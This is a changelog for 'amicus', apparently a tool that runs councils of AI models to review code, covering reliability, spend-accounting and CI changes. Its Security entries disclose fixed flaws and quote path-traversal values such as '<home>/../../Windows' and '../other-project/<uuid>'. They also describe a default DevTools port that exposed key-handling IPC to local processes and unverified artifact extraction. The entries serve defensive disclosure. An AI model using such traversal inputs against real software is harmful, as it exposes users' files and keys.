  the write. A `run.json` that is corrupt, empty or not a JSON object is copied aside to `run.json.corrupt-<id>`
  with a warning, and the run continues instead of failing every later write.
- **On Windows, atomic writes retry for about a second** when another process (antivirus,
  indexer) briefly locks the target, instead of failing at once. `verdict.json` and the
  model-catalog cache now use the shared atomic writer, so a failed write leaves no temp file.
- **Re-tallying a council run no longer double-counts it.** `amicus_council_tally`, the CLI
  tally and the run finish all append to the council ledger. Rows already there (by run, model
  and resolved model) are now skipped, so a run is not double-weighted in the reliability
  averages that pick the fallback chair, while an append cut short by a crash or a full disk
  is completed by the next one. A run's rows are written in one append.
- **A wedged engine can no longer hang a council forever.** Six `abortSession` calls in the
  headless runner had no time limit, so an engine that stopped answering (the reason for the
  abort) left the leg, the fanout and the run unresolved with no `run.json`. Every abort now
  gives up after 5 s. The final poll of a leg could also run unbounded when the sleep crossed
  the deadline, the startup health check (2 s) and the `--tools` tool list (5 s) are now
  bounded, and every owned-server shutdown is bounded and best-effort, so a `close()` that
  rejects or never settles no longer discards a finished leg's usage or hangs the leg.
- **A leg that hit the tool-settle ceiling no longer lets the run report `costExact: true`.**
  Its cost is a floor (the parent's last message and the child's later spend are missing), so
  it now counts as subtree-unknown.

### Security

- **MCP project paths are resolved before the allowed-roots check.** The check compared paths
  as text and never collapsed `..`, so `<home>/../../Windows` was accepted as a project root and
  became the session-store parent and the child's working directory. Paths are now resolved
  (`..` collapsed, symlinks judged by their target), and the resolved path is what is used.
  Case is ignored on Windows, and on macOS only when the volume itself ignores case: on Linux
  or a case-sensitive APFS volume, `/tmp/FOO` is no longer inside an allowed `/tmp/foo`.
- **`parentSession` is validated as a session id** on `amicus_start` and `amicus_fanout`
  (letters, digits, `_`, `-`, optional `.jsonl`), and session resolution refuses an id that
  escapes the project's session directory, including a `.jsonl` symlink whose target lies
  outside it. A link that cannot be resolved is refused rather than thrown. Previously
  `../other-project/<uuid>` could send another project's transcript to an external model.
- **Electron windows no longer open a Chrome DevTools port by default.** The MCP server set
  `AMICUS_DEBUG_PORT=9223` for every child, and interactive mode fell back to 9222, so any
  local process could drive the key-save and key-remove IPC of an open setup window. The port
  is now opt-in: set `AMICUS_DEBUG_PORT` yourself.

### CI

- **The CI council's `gpt` seat moves from `gpt-5.6-terra` to `gpt-6.1-terra`**
  (`.github/amicus-ci-aliases.json`, #295). Its catalog output ceiling is still 128000, so the
  64000 `outputBudget` lands unclamped. That is a catalog read, not a fresh measurement.
- **A council round on a release PR is told it is a release cut.** A release diff can never
  contain work that merged to `main` before the branch was cut, so every round on one objected
  that the headline feature had no runtime code (PR #296 round 3). When the PR head is this
  repo's own `release/*` branch (a fork's is ignored), `council-review.yml`'s briefing now
  opens with a "Release cut" section ahead of the diff. It lists the subjects of the base's
  commits between the last published release and the cut (the release head's merge base, so
  later work on `main` is excluded; paginated; the newest 80 shown), fenced as data rather than
  briefing prose. The absence of runtime code is excused only for a CHANGELOG entry that matches
  a listed commit; any other entry is still a finding. An API failure there is a notice, and the
  framing still ships.
- **The briefing step's env-context fetch now reads the base branch it names.** It used
  `?ref=${BASE_REF}`, but `BASE_REF` was scoped to the alias-map step, so the fetch read
  `?ref=`: the default branch. That was harmless only because every PR targets `main`. The
  step now declares its own `BASE_REF`.

## [4.15.0] - 2026-11-10

### Security

- **Every advisory against the shipped dependency tree is cleared: `npm audit --omit=dev`
  reports 0 vulnerabilities, down from 11 (1 critical, 5 high, 5 moderate).** Ten were
  resolved by a lockfile refresh alone, with no manifest change: `proxy-addr` (the critical
  one -- IP spoofing via an IPv4-mapped IPv6 trust subnet), `@modelcontextprotocol/sdk`,
  `electron` (43.1.1 to 43.8.7), `body-parser`, `undici`, `hono`, `@hono/node-server`,
  `fast-uri`, `ip-address` and `qs`. The eleventh needed a major: **`zod` moves from
  `^3.0.0` (3.25.76) to `^4.6.7`**, which clears a memory-exhaustion advisory in the
  validation of oversized constrained collections. The bump is safe to take here:
  `@modelcontextprotocol/sdk` already declares `zod` `^3.25 || ^4.0`, amicus builds zod
  schemas in exactly one file (`src/mcp-tools.js`) using only core constructors, and it
  never touches zod error shapes. Every shape it builds was measured to VALIDATE
  identically under 4.6.7, and the bump itself changed no runtime code (the release’s own
  runtime change is the named engine sessions below).
- **The published MCP tool schema does change, on four properties, and the change is
  semantically inert.** This is stated because the first cut of this release asserted the
  public surface was unchanged without diffing it, and that was wrong. The SDK converts zod
  to JSON Schema with a different library per zod major (v3 `zod-to-json-schema`, v4
  `zod/v4-mini`), so a dependency bump alone can move the wire. Measured on both sides:
  zod 3 emitted `{"type":"object","additionalProperties":{}}` for all four
  `z.record(z.any())` properties -- `amicus_verdict.record`, `amicus_verdict.seatLoss`,
  `amicus_verdict.degrades` and `amicus_council_tally.runStats` -- and zod 4 emits the same
  plus `"propertyNames":{"type":"string"}`, because zod 3's single-argument `record` carried
  no key schema to emit. (An earlier revision of this entry said three and omitted
  `degrades`: the count came from a truncated grep and was wrong. The whole-surface fixture
  below is what surfaced the fourth, which is the argument for having it.) A JSON object's keys are always strings, so no document that
  validated before fails now and no client behaviour changes; it is a tightening that
  restates what JSON already guarantees. Every other published shape -- string with
  pattern, boolean, number, enum, union, object -- is byte-identical across the bump. A
  changed public surface is also part of why this release is a minor rather than a patch.
  `tools/list` is now pinned whole, as a client receives it, in
  `tests/fixtures/mcp-tools-list.published.json`, regenerated deliberately with
  `node scripts/capture-mcp-schema.js`, so the next such move shows up as a reviewable
  diff instead of an assertion nobody checked.
- **Four test assertions stopped reading zod internals.** Three read `_def.typeName` and one
  read `_def.checks`, both restructured by zod 4. The no-Zod-default checks now assert the
  claim directly (`toBeInstanceOf(z.ZodOptional)` and not `z.ZodDefault`), and the tag
  regex-parity pin is behavioural: a corpus of values is run through both the CLI's
  `TAG_PATTERN` and the MCP schema, which must agree on every one. That replaces a flags
  comparison the rewrite had dropped while claiming to keep it -- no schema-shaped
  assertion can carry a regex flag, so only the acceptance set can be compared.

### Fixed

- **Every engine session is named, so the engine no longer sends a hidden title request.** An
  untitled session made the engine send a second provider request before each leg: a title
  generator carrying the leg's full prompt, at the leg's own output reservation (the engine's
  default 32000 tokens, or 64000 under CI's budget). It returned no usage, so the spend ledger,
  `amicus spend` and a council's `usage` never saw it, and the credit preflight could not count
  its reservation. Council and fanout legs, `amicus start`, MCP starts and interactive chats now
  create their sessions as `amicus <task id>`, which is also the title an interactive chat now
  shows. Measured keyless on opencode-ai 1.18.15 with `scripts/probe-session-title.js`: 4 of 4
  untitled sessions sent the request and 0 of 8 named ones did, half of them created without a
  project directory. CI's keyless integration job now runs that probe on every push, so an
  engine update that brings the request back fails CI (#267).

## [4.14.3] - 2026-10-14

### Fixed

- **Anthropic and OpenRouter keys are checked against endpoints that require a key.** The anthropic
  probe was a `GET` against `/v1/messages`, which answers 405 before it looks at the key, and 405
  counted as a pass. The openrouter probe was the public `/api/v1/models` listing, which answers 200
  to anyone. So the setup wizard, `amicus key` and `amicus doctor`'s key-auth row accepted ANY
  anthropic or openrouter key. They now probe `GET /v1/models` and `GET /api/v1/key`, which answer
  200 to a real key and 401 to a fake one.
- **"Save & Test" in the setup window re-tests a stored key instead of testing its masked hint.**
  For a provider that already had a key, the box was pre-filled with the hint (the first 8
  characters, then bullets), and Save & Test sent the hint as the key. Every vendor failed, each
  with a different error, and pasting a key into the box appended it to the hint. The hint is now
  only the box's placeholder. Typing or pasting replaces it, and Save & Test on the empty box
  re-tests the stored key in the main process, which never hands the key to the window. Picking
  another provider while a test or a removal is still running no longer saves the key under, or
  shows the result on, the provider picked meanwhile, and Save & Test and Remove can no longer run
  at the same time.
- **A rejected key says so in words.** Google's answer to a bad key (HTTP 400, `API_KEY_INVALID`)
  read as "Unexpected response (400)", and a key containing characters no API key has produced
  Node's raw "Invalid character in header content". They are now "Invalid API key (400
  API_KEY_INVALID)" and "The key contains characters that aren't valid in an API key — paste the
  full key". Both are definitive rejections like a 401: the wizard and `amicus key` refuse to save
  them, and `amicus doctor` reports them as rejected. Google's 403 (a disabled API or a quota) is
  still a warning that saves.

## [4.14.2] - 2026-09-29

### Security

- **A `checksums.json` amicus can read that lists no sha256 for the requested Electron artifact now
  refuses it, instead of extracting it unverified.** `expectedDigest` returned the same `null` for
  "this Electron package ships no `checksums.json` amicus can read" (the legacy case) and for "the
  table amicus trusts has no entry for this file", and `verifyArtifactBytes` allowed both, marked
  `unverified`. The second is what a planted `package.json` version produces, and, with no planting
  at all, what `amicus doctor --fix` meets whenever an npx-cache copy was installed with a different
  Electron release than the amicus running the repair (npm resolves the newest `^43` release at each
  install). In that situation a file planted in the Electron download cache for that version was
  extracted into the copy the MCP launches. It is now refused (`integrity: 'unlisted'`) before the
  lock, the cache or the network, so a retry costs nothing and cannot become the re-download loop
  the legacy allow exists to prevent. The message names the version the table covers and the fix:
  repair that copy with its own amicus (`npx -y amicus@latest doctor --fix` for the copy the MCP
  launches), which checks it against its own table and so gives a verified repair, and
  `doctor --fix`'s `→` hint now names that same command (its interactive check, where the refused
  Electron is amicus's own, shows no hint). `AMICUS_ALLOW_UNVERIFIED_ELECTRON=1` accepts such
  an artifact, marked `unverified`, with a warning on stderr. An Electron package with
  no `checksums.json` amicus can read (none at all, or one that is unparseable, empty, or holds no
  well-formed sha256 row) is still extracted and marked `unverified`, as disclosed in 4.9.6.

- **A `path.txt` that names a file outside `dist/` is no longer launched.** `resolveElectronBinary`
  joined the name onto `dist/` unchecked, and `isElectronUsable` only asked whether the result
  existed, so a `path.txt` of `../SIBLING` made any existing file read as the installed Electron: the
  repair never ran, and that file was what the GUI spawned. The resolver now applies the containment
  bound the promote guard (`distHeldExe`) already had, through one shared predicate (`containedExe`).
  A name that climbs out of `dist/`, or out of `ELECTRON_OVERRIDE_DIST_PATH`, resolves to nothing; the
  GUI launch says so and re-provisions, and a provision that succeeds rewrites `path.txt`. Nothing
  that installs Electron writes such a name (Electron's own installer and amicus each write one of
  three fixed names), so this closes a tampered or corrupted file, not an acquisition path.

### Added

- A Chocolatey package is drafted at `packaging/chocolatey/` (untested until a local
  elevated install passes) — not yet published to the community feed.

### Changed

- **A Stage-1 seat whose leg died at its output reservation is no longer retried.** A leg that
  ends `error` with an `OUTPUT_LENGTH:` reason (the provider stopped at the `max_tokens`
  reservation before any answer text) is announced as a dead leg without a relaunch: the
  once-only retry would run on an engine started from the same config.json (the run's shared
  engine, or a per-wave one) with the same `outputBudget`, and the quoted reason already names the
  budget in force and the fix. The notice's reason now ends
  `its once-only retry was skipped: a relaunch reserves the same output budget`; no retry wave is
  launched or billed, and the seat keeps its own first leg as its dead-seat row. The run exits
  degraded (2) as before, or 1 (`COUNCIL_QUORUM`) when fewer than two reviews survive, exactly as
  it would have had the retry died. Every other Stage-1 loss is retried exactly as before, and a
  seat whose retry leg dies `OUTPUT_LENGTH` is announced exactly as before. Measured across every
  CI council run since 4.9.4, both such deaths were retried at the same budget and neither retry
  delivered a review: on run 34376584500 the retry died the same way and billed $0.2224 a second
  time, and on run 35514703539 the retry stopped early and its only "heal" was promoted
  reasoning. (#218)

- `node scripts/generate-docs.js --check`'s cross-link validation now also covers `README.md`
  and every top-level `docs/*.md` file (previously `CLAUDE.md` only), resolving each file's
  relative links against its own directory rather than the project root, and refusing a relative
  link that resolves outside the repository.

### Removed

- **`robustExtract` and the `extract-zip` dependency it was the only caller of.** The Electron
  self-heal has extracted through the in-memory buffer path (`src/sidecar/zip-from-buffer.js`)
  since v4.9.6, with the opt-in native-extractor rescue as its only other path;
  `robustExtract` (`src/sidecar/unzip.js`), which bounded and ran `extract-zip` with a native-unzip
  fallback for a Node-24 stall, had no production caller left. `extract-zip` was amicus's one
  production dependency with an unfixable advisory (GHSA-jmr9-qjv8-65gv, GHSA-7pqw-9j4j-h8q3, both
  high severity, no fixed version at 2.0.1) — `npm audit --omit=dev` no longer reports it.
  `nativeUnzipPlan`, `UNSAFE_PATTERNS` and the `yauzl` dependency are unchanged: the native-extractor
  rescue (`electron-native-plan.js`) still uses the first, and `UNSAFE_PATTERNS` is still what
  `tests/sidecar/unzip-refusal-strings.test.js` checks `yauzl`'s and `zip-entry-write.js ::
  outOfBound`'s wording against. It is now also what the in-memory extractor classifies with:
  `zip-from-buffer.js :: NAME_REFUSAL` is built from it instead of repeating three of its wordings,
  so the list the tests check is the list that runs.
- **The unused `tiktoken` dependency.** Declared for future exact tokenization but never required
  anywhere in `src/` — token sizing has always used a length/4 heuristic (`src/context.js`,
  `src/context-compression.js`).

### Fixed

- **`council run` no longer merges a second run into a folder that already holds one.** Started
  with an `--out-dir` (or the MCP tool's `outDir`) that held another run's `run.json`, or a
  finished record under the same run id, a run merged its record into the old one key by key: the
  old `createdAt` and `completedAt` stayed, and an old `aborted` status never lifted. Both doors
  now refuse before writing anything, naming the run already there, or saying that its `run.json`
  is not a readable run record: pick a folder with no `run.json` in it, or move the old run's
  folder aside (for a reused `--run-id`, pass a fresh one, or none). A folder with other files but
  no `run.json` (a briefing, CI's routing file) is accepted as before, and so is the MCP tool's
  own live pre-seeded record. The `second-opinion` skill now takes the next free numbered run
  folder (`output/<stem>-council-2/`, …) for a second council on the same document. (SL-4)
- **`amicus list --json` now reports a failed council-run enumeration on stderr.** The human
  listing already said `council runs: unavailable (<reason>)`, but under `--json` a failed
  enumeration looked exactly like a project with no council runs. The line now goes to stderr,
  after any `--limit` notice; stdout is unchanged, the empty listing included. (#206-r4-C2)
- **Council reports (`report.md`, `report.html`) print `?` for a vote they do not recognize.** A
  verdict other than agree, dispute or neutral rendered as the literal `undefined` in the markdown
  and HTML matrices; both now print `?`, as the Council Workspace matrix already did. A missing
  vote is still a blank cell. (B-CV-11)

- **`amicus doctor --fix`'s interactive Electron check now says when its self-heal is
  unverified.** It reported `installed (self-healed)` whatever the repair returned, while the
  MCP-launch check already added an `UNVERIFIED` mark. Both now print the same mark, so an artifact
  no published sha256 covered, or one `AMICUS_ALLOW_UNVERIFIED_ELECTRON=1` let through, is named
  as unverified in the self-heal line, as `docs/troubleshooting.md` says.

- Corrected stale shipped-docs claims. `docs/DISTRIBUTION.md` said the MCP Registry publish was
  still pending (amicus has been published there since v1.9.1, 2026-07-03) and that the
  community-marketplace submission was awaiting Anthropic review (it was never listed, and is to
  be resubmitted). `docs/ROADMAP.md`'s "Deferred out of v4.4.1 into v4.5 (2026-07-27)" table
  struck through only LC-5 as closed; CA-4, RN-1, RN-5, RN-11 and TST-3 (shipped v4.5-v4.7) and
  TST-2 (shipped 2026-07-27) now strike through too.

- **Three moderate advisories in the repository's locked production tree.** The lockfile held
  `undici` 7.29.0, which reaches it through `@electron/get` (an optional dependency, `^7.24.4`):
  GHSA-3wwx-pv8p-q78v (a denial of service through an unhandled error in WebSocket
  permessage-deflate decompression). It also held `ip-address` 10.4.0, which reaches it through
  `express-rate-limit` (`^10.2.0`) and `socks` (`^10.0.1`): GHSA-rpw4-54j3-4h4q
  (`Address6.isLinkLocal()` recognizes `fe80::/64` rather than `fe80::/10`) and GHSA-2vr4-cq9g-pvrc
  (no classifier recognizes the NAT64 local-use range `64:ff9b:1::/48`). Fixed by moving those two
  lockfile entries to 7.30.0 and 10.7.2, inside the same ranges (#283). The lockfile is not
  published: an install resolves both fresh inside those ranges. With `extract-zip` removed (see
  Removed), `npm audit --omit=dev` now reports no vulnerabilities.

## [4.14.1] - 2026-09-28

### Added

- **The shipped `second-opinion` skill's `MODEL-NOTES.md` seed now carries the #135 record and
  #257's rule.** First-token time on the CI egress is continuous and wide (gpt 8–18 s … glm
  157–411 s), is not driven by input size, and has a busy-stream tail that a single-upstream pin
  does not remove; a seat that answers only in its reasoning channel has delivered nothing, which
  is how 4.14.0 treats it. Per-model CI notes for glm, qwen, deepseek and gpt. The seed is copied
  only when no `MODEL-NOTES.md` exists, so an existing install keeps its own copy.

### Changed

- **A `runStats` row whose leg produced nothing that was checked now says `conformance: none`,
  not `clean`.** `conformance` records which ask parsed: `clean` the first, `repaired` a later
  one, `unstructured` no ask. A leg that never returned, or whose output was never used, had no ask
  checked at all, and 4.14.0 documented such a row as carrying `clean` by default. It now carries
  `none`. That covers a dead or promoted Stage-1 seat, a first attempt its retry superseded, a
  failed chair attempt, the chair give-up row, and a Stage-2 judge that never returned. Where only
  such rows decide a reliability-ledger row, that ledger row now records `none`, so
  `amicus council stats --json` counts it as `none` rather than `clean`. `none` ranks below every
  other value, so a checked bench leg's value always wins over it. Ledger rows written by earlier
  releases are unchanged, so a model's history mixes their `clean`-for-dead rows with new `none`
  rows. (#244)

### Fixed

- **Three moderate `hono` advisories in the repository's locked production tree.** `hono` reaches
  it through `@modelcontextprotocol/sdk` (directly and through `@hono/node-server`), and the
  lockfile held 4.13.0, inside all three advisories' ranges: GHSA-g6gw-c38x-mqfc (unbounded
  dot-notation nesting in `parseBody()` can exhaust memory), GHSA-crvj-82cr-hjcx (the query parser
  reads parameters after the URL fragment) and GHSA-gqvv-2mrq-wpjv (an incomplete fix for `toSSG()`
  writing outside its output directory). Fixed by a targeted update of that one package from
  4.13.0 to 4.13.9, one lockfile entry, inside the SDK's `^4.11.4` range. The lockfile is not
  published — an install resolves `hono` fresh inside that range — and amicus runs only the SDK's
  stdio transport, so it never runs the affected code. `npm audit --omit=dev` now reports only
  `extract-zip`, a direct dependency with two high advisories (GHSA-jmr9-qjv8-65gv,
  GHSA-7pqw-9j4j-h8q3) whose latest release, 2.0.1, is inside both, so no version fixes them;
  amicus's own Electron extraction refuses symlink and traversal entries (4.9.5).

## [4.14.0] - 2026-09-25

### Changed

- **A seat that answers only in its reasoning channel no longer has its deliberation adjudicated
  as its review.** When the engine's last message carried reasoning and no text part, the mirror
  promotes the reasoning to the leg's output (so a solo `amicus start` still shows an answer —
  unchanged, and the leg's `metadata.json` now says `promoted: true`). A council now treats such a
  Stage-1 leg as no deliverable: it is not materialized as a review, the once-only Stage-1 retry
  fires, and a seat whose retry repeats it is a lost seat — dead-seat row, a `Notice:`, exit 2, and
  `seatLoss` when `--critic` was requested — and the census counts it as not reviewed. Every announcement names the cause: `… with
  no usable output — it answered only in its reasoning channel (40332 reasoning / 1 output tokens,
  finish 'stop'), which is not a review`. A Stage-2 judge that answers this way is never used as
  it stands, however well its deliberation happens to parse: it is relaunched once with the
  original bundle briefing (its first `-q<N>` attempt), a relaunch that answers with real but
  unparseable text gets the one remaining repair, and a relaunch that answers in its reasoning
  channel again — or dies — stands the judge down; a `Note:` on `judge-reasoning-only` records
  which, and when fewer than two judges remain usable the thin-cross-review reason says `answered
  only in the reasoning channel and was not rescued`. A promoted judge whose relaunch answered for
  real but did not parse, and whose repair then answered in its reasoning channel, stands down as
  `relaunch-repair-promoted` and the note says so — a schema failure and a refusal to produce text
  are different fixes. No `judge-<seat>.md` is written from a promoted leg; the relaunch's real
  text is the judge artifact. The relaunch is recorded as one: a `role: 'relaunch'` runStats row (a
  promoted judge's first relaunch; a promoted defence's or re-vote's relaunch that produced nothing
  usable), a rescued judge's row and its tally/verdict copies carry `rescued: true` beside
  `promoted: true`, and the `judge-reasoning-only` note's `data` names `relaunchWaveId` and
  `usedWaveId`; `conformance` keeps its three values and means how many asks it took to parse. A
  promoted repair of a real defence or re-vote never replaces the real text it failed to repair,
  and the debate note names whose repair — or relaunch — answered in its reasoning channel. The
  debate note names a promoted retry whichever branch its leg took — a promoted defence or re-vote
  whose relaunch came back promoted again is named even when that relaunch superseded the first
  leg. A judge whose own answer was real but unparseable and whose repair comes back in the
  reasoning channel is announced too, on the same channel, with a `Note:` that names the repair
  rather than the judge's answer.
  Every reader of a leg in the council now treats a promoted leg as no deliverable: Stage-1
  reviews (not materialized; the once-only retry fires); the Stage-1 `-p<N>` and Stage-2 `-q<N>`
  repair solos (a promoted repair is a failed repair attempt inside the existing bound); the chair
  (its walk retries and falls back exactly as for a chair with no output, its verdict-line repair
  reads no `VERDICT:` line from reasoning, and `chairAttempts[]` records `no-output` with the
  reason `answered only in its reasoning channel (…); no synthesis to read`); debate defences and
  re-votes (unparseable: the original stands (a defence as `no-response`; a re-vote leaves the
  judge's provisional verdict), the one bounded repair is a relaunch with the original briefing,
  and the row keeps the real leg with `promoted: true`). A promoted defence, re-vote or judge is
  never repaired against its deliberation: its one retry is a relaunch with its original briefing —
  the defence brief, the shared re-vote bundle, the Stage-2 bundle — so no repair prompt anywhere
  carries a promoted deliberation (149 KB in the measured case) as "the text to correct". No
  `rebuttal-<seat>.md` or `revote-<seat>.md` is written for a promoted defence or re-vote itself (a
  repair leg that answers with real text is materialized as before): `materializeDebate` skips it as
  `materializeReviews` does; the reasoning stays in the leg's session `summary.md` and in
  `wave.json`, and the row is the record. The fallback-substitution chain is unchanged: a
  reasoning-only answer is not a capacity signal and earns no substitute. The engine's `finish`
  string is reduced to identifier characters (`A-Z a-z 0-9 _ . : -`, at most 40) before any
  announcement interpolates it, so a provider-controlled finish cannot open a link, a code span, a
  tag or emphasis in any prose surface that renders it — the stderr `Notice:` lines, run.json, and
  the Markdown `amicus council report` prints (the sticky PR comment never renders it); an
  underscore survives only inside a word, where Markdown cannot open emphasis; the token
  parenthetical every announcement shares has one home (`promoted.js :: tokenSplit`).
  The Stage-1 dead-leg announcements bound the engine's error text the same way the Stage-2
  judge-death prose already did — at its own cap — one line, no control characters, at most 800
  characters, a cap
  measured to pass every reason amicus itself mints; every retry announcement bounds the engine's
  reason text the same way on every arm, and the operator's
  `OPENCODE_EXPERIMENTAL_OUTPUT_TOKEN_MAX` value is quoted bounded (96 characters), so the longest
  reason amicus can mint is now a computable worst case rather than a sample — a measured 620
  characters on the corpus's pinned rows, 660 over all legal inputs, 140 under the 800 cap — while
  `data.reason` keeps the verbatim text.
  A promoted leg whose provider reported no token usage says `token usage not reported` in every
  announcement instead of a fabricated `0 reasoning / 0 output tokens` — a usage record with no
  positive count is not a report, since a promoted leg produced the reasoning it promoted and a
  length stop consumed its reservation — and the same rule governs the OUTPUT_LENGTH reason and
  the output-truncated note, all three homes testing each count the same way (an integer, never
  negative); the leg document and the spend ledger still carry the summed zeros
  (filed in `BACKLOG.md` under #257 — `pricing.js :: sumPerMessageUsage`).
  The fact rides every leg document (`promoted: true`, emit-when-true, declared in
  `run.schema.json`, the tally schema and, on its open leg objects, `wave.schema.json`).
  Measured motive: PR #254 round 1, where 40,332 reasoning
  tokens and 1 output token became a 149 KB "review", 92 % of the Stage-2 bundle; three of four
  judges died on it. **Upgrade note:** a seat that 4.13.0 counted as reviewed on a promoted answer
  is now retried and, if it repeats, counted lost, and the run exits 2; a Stage-2 judge, chair,
  defence or re-vote that 4.13.0 accepted on a promoted answer is now relaunched once or stands down;
  `finish: 'length'` with no text is still the `OUTPUT_LENGTH` death it was. A seat that answers
  only in its reasoning channel on every call will lose every council it sits on — retried once,
  then lost, exit 2 — by design: re-seat it; a pre-flight warning for such a seat is filed. (#257; closes the write-back half of #242's item 1
  by removing its worst input)

## [4.13.0] - 2026-09-18

### Changed

- **The no-output backstop asks the engine before it kills, and gives a busy session one more
  window.** At its deadline a leg that has produced nothing now reads the engine's `session.status`
  once: `busy` or `retry` (with the next attempt inside reach) extends the window exactly once —
  doubled and clamped strictly below the leg `--timeout`, the Stage-1 retry's own formula, so the
  named diagnosis survives — and `idle`, an unrecognised arm or a probe that could not answer kills
  as before. The death report says which: `… (session: busy) — window extended once from 480s to
  912s at 481s on session busy`, or `— not extended: the window is already at its clamp below the leg
  cap` (the CI retry leg, already at 912 s), or `— not extended: the engine schedules its next attempt at …, past
  the extended window`, or `— not extended: the extended window had already passed when the decision
  ran`; a kill that was never a candidate is byte-identical to 4.12.0's. After an extension the head
  of the report names both numbers — the window it actually waited out and the one it started from:
  `NO_OUTPUT_BACKSTOP: no output, reasoning, or tool calls in 912s — the AMICUS_NO_OUTPUT_BACKSTOP_MS
  window (0 disables) of 480s, extended once`, so the doubled figure is never read as the value of
  that variable. Where the two window figures round to the same second — which the clamp itself can
  produce — both are printed in milliseconds instead (`from 2800ms to 2850ms`), so an extension is
  never reported as `from 3s to 3s`; the production pair is unaffected. The status read the decision
  runs is bounded by the leg time remaining as well as by its own five seconds, so a slow engine can
  no longer push the kill past the leg `--timeout`. Every leg
  the backstop fired for carries a `backstop` record on its document — the FINAL attempt's, since a
  fallback substitute re-running in the same leg dir starts clean — (`windowMs`, `firedAtMs`,
  `status`, `extended`, and `extendedToMs` or `why` — with `retryNextIso` when the engine's next
  attempt was the reason) — including a leg the extension SAVED, which
  is how the next corpus counts what the lever bought. Measured motive: on amicus 4.12.0 every one
  of 6 backstop kills across two CI rounds reported `(session: busy)`, and the four retries that
  healed them first spoke at 380 s, 28 s, 133 s and 503 s — the last past the 480 s wall — while the
  fifth died busy again at 914 s. CI's job worst case is
  unchanged (a streaming first attempt was always bounded by the leg cap, not the backstop); the
  live model probe's 30 s window may now run to 60 s for a session the engine reports busy.
  `AMICUS_NO_OUTPUT_BACKSTOP_MS=0` still disables everything. (#251 item 1; the owner ruled that
  #135 closes when this ships)
- **The CI council can pin a seat's OpenRouter upstream through `COUNCIL_PROVIDER_ROUTING`, and
  ships with it blank.** `.github/workflows/council-review.yml` writes an `opencode.json` carrying
  only `provider.openrouter.models.<id>.options.provider` into the run directory before the paid
  step, so a pinned bench model is served by the upstream(s) named and — with a single-slug `only` —
  its outcomes are attributable by construction, since nothing in a run records the serving
  upstream. **No pin is in force by default:** the #202 Lever 2 experiment ran two live rounds with
  qwen pinned to `reka` and did not remove the tail: both pinned first attempts died at the
  no-output backstop, round 1's retry died too (912 s) and lost the seat, and round 2's retry and
  judge leg then completed through `reka` — so a merge-gating seat is not left on a single upstream
  for no measured benefit. When a pin is set, the document is validated before it
  is written — structure, documented OpenRouter routing keys, and that every pinned model id is one
  this run's provisioned alias map actually seats, each failing the job loudly; a keyless pre-run
  check asks OpenRouter's public endpoints route whether every named upstream is listed and serving
  and SKIPS the pin for that run if not (fail-closed, warning only); the engine's forwarding of the
  file is pinned by a keyless canary
  (`tests/probe-provider-routing-canary.integration.test.js`); and a post-run step warns, never
  fails, when a pinned model's leg died. The file ships inside the `council-run` evidence artifact,
  so an archived run says what routing was in force for it. (#202)

## [4.12.0] - 2026-09-17

### Added

- **CI credit preflight** — `.github/workflows/council-review.yml` now asks, before any seat is
  dispatched, whether the money on the key can fund the reservation each seat makes. Between the
  bench pre-flight and the paid council step it reads three things and rules on them with
  `src/utils/council-credit-preflight.js :: decideCreditPreflight`:
  - **two key facts, because they are two facts.** `GET /api/v1/key` reports the key's monthly
    CAP; `GET /api/v1/credits` reports the ACCOUNT's balance
    (`openrouter-credit.js :: checkOpenRouterBalance`). A key with no cap at all on a depleted
    account is not healthy. The smaller of the two governs, and an unanswered balance read is
    never `ok`.
  - **the per-request RESERVATION, not the aggregate.** OpenRouter refuses on one request's
    `max_tokens` reservation, never on `--max-cost`. `council-credit-reservation.js` prices each
    bench row at `outputBudget x that row's completion price`, taking the budget and the bench ids
    from the alias map this job provisioned and the prices from a keyless `GET /api/v1/models`. It
    reports four figures: the **cheapest** seat, the **dearest**, the **sum** over the bench (what
    the concurrent first wave holds), and the **chair** priced apart — the chair runs sequentially
    after the wave, so its price is reported but never gates the bench.
  - **the run's own cost ceiling**, as a spend bound only.

  The outcomes: **refuse** (`::error::`, exit 1, nothing dispatched) only when the key can fund
  nothing at all — free tier, money at or below zero or below one cent, or money below the
  **cheapest** bench seat's reservation; **warn** (`::warning::`, exit 0) when refusals are likely
  — money below the dearest seat (the dearest seat(s) will be refused, though a cheaper quorum may
  still seat), below the bench's concurrent sum, or below the chair's reservation — or when
  anything could not be read: an unanswered probe, an unpriced bench, an unreadable cap or an
  unusable ceiling; **ok** otherwise. Separately, money below the run's ceiling **clamps**
  `effective_max_cost` to the money, exact to the cent, which the paid step validates and passes
  as `--max-cost`.

  **What this guarantees, stated in every decision message it prints** (the step-level messages
  report that the check did not run, so they qualify nothing): it refuses when a refusal is
  certain and warns when one is likely, and it bounds aggregate spend. **What it cannot do:**
  prevent a per-request refusal once seats are dispatched — reservations are charged concurrently
  and settle asynchronously, so the money available to leg four is not knowable before legs one to
  three exist. Nothing but a genuine refusal can fail the step: a missing, broken or renamed
  module, a probe that throws or rejects, and any unhandled rejection all warn and continue, and
  every annotation is mirrored into the run's step summary. The key never appears in any output.
  Motivated by run 35143585179, where four of seven legs were refused in 2–3 s — gpt's retry
  saying `You requested up to 64000 tokens, but can only afford 56097` — consuming their once-only
  retries and losing the round's quorum for $0.003. (#256)

### Changed

- The setup window's key IPC handlers (`sidecar:validate-key`, `sidecar:save-key`) moved from
  `electron/ipc-setup.js` to `electron/ipc-keys.js` (300-line size gate). Channel names, return
  shapes and behaviour are unchanged. (#212)

### Fixed

- **The shipped `second-opinion` skill's `MODEL-NOTES.md` `NO_OUTPUT_BACKSTOP` bullet said 120s
  and claimed "the retry reuses the same threshold" — both stale since the default moved to 300s.**
  Corrected to the v4.11.0 source: 300s default (`DEFAULT_NO_OUTPUT_BACKSTOP_MS`), the retry's
  actual escalation rule (doubled, clamped strictly below the leg cap), the tool-call disarm, and
  `ttftMs` as the disarm moment usable to size an override. (#245)
- `config.json` is written atomically (temp + rename), so a **process** crash mid-write can no
  longer truncate it — crash atomicity only; the temp and its directory are not fsync'd, so
  power-loss durability is not claimed. An existing (resolvable) symlinked `config.json` is
  followed to its target instead of being replaced by a regular file; a dangling link is still
  replaced. The alias-conversion Notices print only after the write lands, and the caller's config
  object is left untouched until then, so a failed write no longer reports conversions that did not
  happen nor diverges memory from disk; a dead stderr after a committed write no longer makes the
  save throw. (#258)
- The setup window's `sidecar:save-key` IPC now validates the key in the MAIN process before it
  persists anything, mirroring `amicus key`'s rule exactly (only a 401 blocks a save; 403, 429,
  5xx, an unexpected status and an unanswered probe still save). The renderer's validate-then-save
